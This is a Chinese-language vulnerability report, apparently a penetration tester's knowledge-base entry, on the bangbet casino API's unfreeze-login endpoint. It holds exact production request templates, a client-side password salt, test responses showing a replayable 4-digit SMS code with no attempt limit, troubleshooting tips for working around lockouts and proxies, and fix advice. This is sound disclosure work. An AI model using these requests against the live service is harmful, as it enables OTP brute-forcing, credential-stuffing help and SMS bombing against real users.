# bangbet casino-api 解冻登录接口：4 位短信第二因子无尝试上限 + 成功后不消费可重放

## 资产 / 指纹
- 生产：`https://casino-api.bangbet.com/api/center/unfreeze/code/login/new`
- UAT（同构，端到端实测点）：`https://uat-casino-api.pocketcoins.co/api/center/unfreeze/code/login/new`
- 发码：`POST /api/payments/sms/code`（本场景 `verityCodeType=14`）；另有 `/api/payments/sms/voice/call`
- 前端来源：`/auth` 的 `index-839da72f.js` + `chunks/unlock-0919fec1.js`（字段名、password 拼盐、codeLength=4 均在此）
- 响应信封：`{"result":<int>,"info":<str|null>,"data":<any>,"arrs":null,"success":<bool>}`
- 通道一致性：`casino-api.bangbet.com` 经 GA `75.2.6.166`（Host 头保持）与 `casino-apic.bangbet.com` 响应逐字节相同，说明是同一后端 vhost。

## 前置条件
1. 一个**已知当前密码**的账号。
   - UAT 可用 `/api/center/nootp/register` 自建（见 kb `pocketcoins-uat-nootp-register-no-recaptcha-mint-token`），本次用 254733344455 / userId 23181047，未触碰真实用户。
2. 先对该账号发过一次 `verityCodeType=14` 的短信码。UAT 为固定桩码 `1234`；生产为真码（本次未取得）。
3. `password` 提交值为 `md5(明文 + 'E6AgEAAkEAno2nAMc3b')`（客户端拼盐，取自 `unlock-0919fec1.js`）。
4. 匿名可达（无 Cookie / 无 token）。执行机有系统代理时必须 `--noproxy '*'`，否则代理页污染状态码与 body 体积判据。

## 请求模板

发码（匿名、无服务端 reCAPTCHA：`h5Response` 留空仍下发）：
```http
POST /api/payments/sms/code HTTP/2
Host: casino-api.bangbet.com
Content-Type: application/json

{"account":"<254国际格式手机号>","sessionId":"","verityCodeType":14,"version":2,"codeLength":4,"did":"<任意UUID>","sourceDomain":"https://<站点>","h5Response":"","channel":"","platform":3}
```
→ `HTTP 200 {"result":1,"info":null,"data":"35","success":true}`，`data` 是**该号剩余冷却秒**，不是验证码。

解冻登录（OTP 第二因子）：
```http
POST /api/center/unfreeze/code/login/new HTTP/2
Host: casino-api.bangbet.com
Content-Type: application/json

{"account":"<254国际格式手机号>","device":{"udid":"<任意>"},"password":"<md5(明文+salt)>","platform":3,"channel":"KSWVVSYS","code":"<4位数字>","verityCodeType":14}
```

## 实测响应（UAT 自建号 254733344455）
```
# 错码
{"result":1004,"info":"Invalid verification code.","data":null,"arrs":null,"success":false}

# 正确码 1234 + 正确密码（第1次）
{"result":1,"data":{"token":"<REDACTED>","secretKey":"<REDACTED>","userId":"23181047",...},"success":true}

# 同一码 1234 + 正确密码（第2、第3次）
{"result":1,"data":{"token":"<REDACTED>",...}}       ← 未被消费，可重放
{"result":1,...}                                       ← 第3次仍成功

# 正确码 + 错密码
{"result":1001,"info":"The password is incorrect. Please try again."}   ← 码通过后才校验密码

# 正确码 + 连续 5 枚错密码
第1~4次 {"result":1001}
第5次起 {"result":1016,"info":"You've entered the wrong password too many times. Please try again 10 minutes later."}

# 密码未被改写：下发码后原密码 login result=1，预设新密码 1001
# TTL：16:46:19 发出的码在 16:50:04 仍通过 ⇒ ≥ 3m45s
```

## 生产侧（未注册对照号 254711122233）
```
code=int0/["0"]/000000/abcd/"0000 "/明文密码 → 全部 {"result":1004,"info":"Invalid verification code."}
18 次不同错码（1.2s 间隔）+ 5 次格式变体 → 全部 HTTP 200 result=1004，无 429、无 1016
之后 POST /api/center/checkUsername 该号仍 {"result":1005}（未注册），说明码校验口不因账号不存在而提前拦截
```

## 判据表
| 现象 | 结论 |
|---|---|
| 错码 → `1004 Invalid verification code.` | 进入真实校验分支，该号存在有效 OTP 会话 |
| 错码之后正确码仍 `result=1` | 失败尝试**不使码失效**（无失败计数、无作废） |
| 同一码连发 2~3 次全部 `result=1` | 校验成功后**不消费该码**，可重放 |
| 连续 ≥18（生产 ≥25）次错码无 429 / 无锁定 / 无时延递增 | **无尝试次数与频率限制 → 4 位 10^4 可穷举** |
| 正确码 + 错密码 → `1001` | 密码仍是必填且强校验，**不是免密接管** |
| 正确码 + 第 5 枚错密码 → `1016` | 密码侧锁定仍在，该接口无法绕开 1016 |
| `result=103 Invalid operation` | body 结构不对：缺 `code`/`account`、`code` 为空/null、或 `verityCodeType` 用了 1/2 |
| `1008 Please wait for a moment…` | 发码口按号冷却（58~100s），与校验口无关 |

## 影响边界（必须写进报告）
- 成立：**短信二次因子失效** —— 4 位码可枚举、错码不清零、成功后不消费，任何把 `unfreeze/login/new` 的 OTP 当唯一强因子的场景，其第二因子不提供实际防护。
- 不成立：**免密账号接管**。接口在码通过后强制校验当前密码，且与 `/api/center/login` 共享 1016 账号级锁定（实测第 5 次错密码锁 10 分钟）。"仅凭验证码即可解冻/重设密码"的假设已排除。
- 真实风险场景：已知密码的撞库组合（密码对了但被风控/解冻闸门挡住时，OTP 不再是屏障）；以及 OTP 通道被滥用（发码匿名 + 无 reCAPTCHA → 短信轰炸与成本消耗）。

## 修复建议
- 该 OTP 必须在**校验成功后立即删除**（一次性语义），失败则累加计数并在 N 次后作废；计数键用 account + device.udid + IP。
- 与 `/api/payments/sms/code` 共用同一风控计数器，发码同样要求 reCAPTCHA/滑块票根服务端校验。
- 长度改 6 位、TTL 压到 2~3 分钟、失败响应加随机时延。

## 失败 / 误判排查
- 恒 `1004` 且从未出现 `result=1`：账号没有有效 OTP 会话（先发码，注意 UAT 只有固定码 1234）。
- 恒 `1001`：密码值错 —— 检查是否用 `md5(明文 + 'E6AgEAAkEAno2nAMc3b')`，不是明文也不是裸 md5。
- 第 5 次起 `1016`：密码侧已被锁 10 分钟，换号或等待。
- `103`：`code` 字段为空/缺失，或 `verityCodeType` 传 1/2（解冻登录只认 14）。
- body 体积突变 / 403 CloudFront 页：走了系统代理，加 `--noproxy '*'` 直连（必要时 `--resolve` 对齐 SNI/Host）。

## 相关工作（同产品已验证面）
- kb 1557 `bangbet-casino-api-sms-code-no-recaptcha-no-iplimit`：发码口无服务端 reCAPTCHA、无 IP 频控 → 本条的放大器。
- kb 1561 `bangbet-casino-api-center-checkcode-4digit-otp-no-attempt-li`：`/api/center/checkCode` 同样无尝试上限（不同接口）。
- kb 1565 `bangbet-casino-api-center-login-account-lockout-3x10min-dos`：1016 锁定的 DoS 面。
- kb 1582 `pocketcoins-uat-fixed-otp-1234-findpassword-account-takeover`：UAT 固定码 1234 → findPassword 改密接管（**该路径才是真接管**，本条两码事）。